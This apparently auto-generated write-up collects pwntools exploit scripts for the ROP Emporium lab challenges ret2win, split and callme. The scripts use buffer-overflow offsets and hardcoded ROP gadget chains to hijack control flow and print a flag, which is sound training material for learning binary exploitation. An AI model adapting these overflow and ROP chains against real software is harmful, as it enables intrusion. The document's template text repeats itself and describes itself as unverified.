# rop emp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BC22F25BFFAF57F7`
> Repository: jesusgavancho/obsidian
> Original path: labs/pwn/rop-emp.md
> Source: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/pwn/rop-emp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

https://ropemporium.com/ [x] ret2win: 32, 64 [x] split: 32, 64 [x] callme: 32, 64 [x] write4: 32, 64 [x] badchars: 32, 64 [ ] fluff [ ] pivot [ ] ret2csu

## Concept

https://ropemporium.com/ [x] ret2win: 32, 64 [x] split: 32, 64 [x] callme: 32, 64 [x] write4: 32, 64 [x] badchars: 32, 64 [ ] fluff [ ] pivot [ ] ret2csu

## Objective

Reproduce the documented solution for rop emp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
from pwn import *

elf = ELF('./ret2win32')
io = gdb.debug('./ret2win32', 'b main')
io.sendline(cyclic(44) + p32(elf.sym['ret2win']))
io.interactive()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
from pwn import *

elf = ELF('./ret2win')
io = process('./ret2win')
io = gdb.debug('./ret2win', 'b*pwnme+109')
io.sendline(cyclic(40) + p64(0x40053e) + p64(elf.sym['ret2win']))
io.interactive()
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
from pwn import *

# rabin2 -z split32
# 000 0x00001030 0x0804a030  17  18 (.data) ascii /bin/cat flag.txt

# gdb
# usefulFunction address: 0x08048657

payload = b'A'*44 + p32(0x8048657) + p32(0x804a030)
io = process('./split32')
print(io.recvuntil('> '))
io.sendline(payload)
print(io.recv())
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
from pwn import *

# ROPgadget
# 0x0000000000400883 : pop rdi ; ret

# rabin2 -z
# 000 0x00001060 0x00601060  17  18 (.data) ascii /bin/cat flag.txt

# address of usefulFunction: 0x400807
payload = b'A'*40 + p64(0x400883) + p64(0x601060) + p64(0x400810)

r = process('./split')
r.recvuntil('> ')
r.sendline(payload)
print(r.recv())
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from pwn import *

# ROPgadget
# 0x08048576 : add esp, 8 ; pop ebx ; ret
# 0x080488a9 : pop esi ; pop edi ; pop ebp ; ret

payload = b'A'*44

# 0x080485c0  callme_one@plt
# 0x08048620  callme_two@plt
# 0x080485b0  callme_three@plt

payload += p32(0x080485c0) + p32(0x08048576) + p32(0x01) + p32(0x02) + p32(0x03)
payload += p32(0x08048620) + p32(0x08048576) + p32(0x01) + p32(0x02) + p32(0x03)
payload += p32(0x080485b0) + p32(0x08048576) + p32(0x01) + p32(0x02) + p32(0x03)

# io = gdb.debug('./callme32','b main')
io = process('./callme32')

print(io.recvuntil('> '))
io.sendline(payload)
print(io.recvall())
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```python
from pwn import *
payload = b'A'*40

# ROPgadget
# 0x401ab0 : pop rdi ; pop rsi ; pop rdx ; ret
# 0x4017d9 : ret

# rabin2 -s
# callme_one: 0x401850
# callme_two: 0x401870
# callme_three: 0x401810

payload += p64(0x4017d9)
payload += p64(0x401ab0) + p64(1) + p64(2) + p64(3) + p64(0x401850)
payload += p64(0x401ab0) + p64(1) + p64(2) + p64(3) + p64(0x401870)
payload += p64(0x401ab0) + p64(1) + p64(2) + p64(3) + p64(0x401810)

# io = gdb.debug('./callme', 'b *0x401a56')
io = process('./callme')

io.recv()
io.sendline(payload)
io.interactive()
```

## Source

- Repository: `jesusgavancho/obsidian`
- Path: `labs/pwn/rop-emp.md`
- Commit: `74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc`
- URL: https://github.com/jesusgavancho/obsidian/blob/74b027cff8d3e1b8cc448ba8fbb89b87b24f6dfc/labs/pwn/rop-emp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
